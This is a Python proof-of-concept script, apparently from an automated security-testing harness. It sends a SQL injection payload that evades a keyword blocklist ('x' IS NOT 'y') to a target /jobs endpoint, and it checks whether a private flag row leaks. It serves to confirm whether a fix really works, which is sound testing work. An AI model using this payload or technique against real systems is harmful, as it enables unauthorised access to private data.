"""Variant (tag: sqli): injection that uses NO blocklisted keyword at all.

Distinct technique: instead of smuggling ``OR``/``UNION``/``SELECT`` past the
case-sensitive blocklist by doubling them, this payload changes the query's meaning
with operators the blocklist never looks at. ``x' IS NOT 'y`` turns the filter into
``type = 'x' IS NOT 'y'``, which SQLite parses as ``(type = 'x') IS NOT 'y'``: the
equality is 0 for every row, and ``0 IS NOT 'y'`` is true, so every row is returned,
the private one included. Because no blocklisted token appears, a fix that only
"hardens" the keyword blocklist (case-insensitive, loop-until-clean, longer list)
still pastes the payload into SQL and still leaks.

Targets only ``argv[1]``. Never prints the flag value; prints a verdict word only.
"""
import json
import os
import sys
import urllib.error
import urllib.request

base = sys.argv[1].rstrip("/")
flag = os.environ["ARES_RUN_FLAG"]

# No blocklisted token: only string quotes and the IS NOT operator.
payload = "x' IS NOT 'y"


def post_jobs(job_type: str) -> tuple[int, str]:
    body = json.dumps({"job_type": job_type}).encode("utf-8")
    req = urllib.request.Request(base + "/jobs", data=body, method="POST",
                                 headers={"Content-Type": "application/json"})
    try:
        resp = urllib.request.urlopen(req, timeout=15)
        return resp.getcode(), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


try:
    _code, text = post_jobs(payload)
except Exception:
    print("inconclusive")
    sys.exit(2)

if flag in text:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
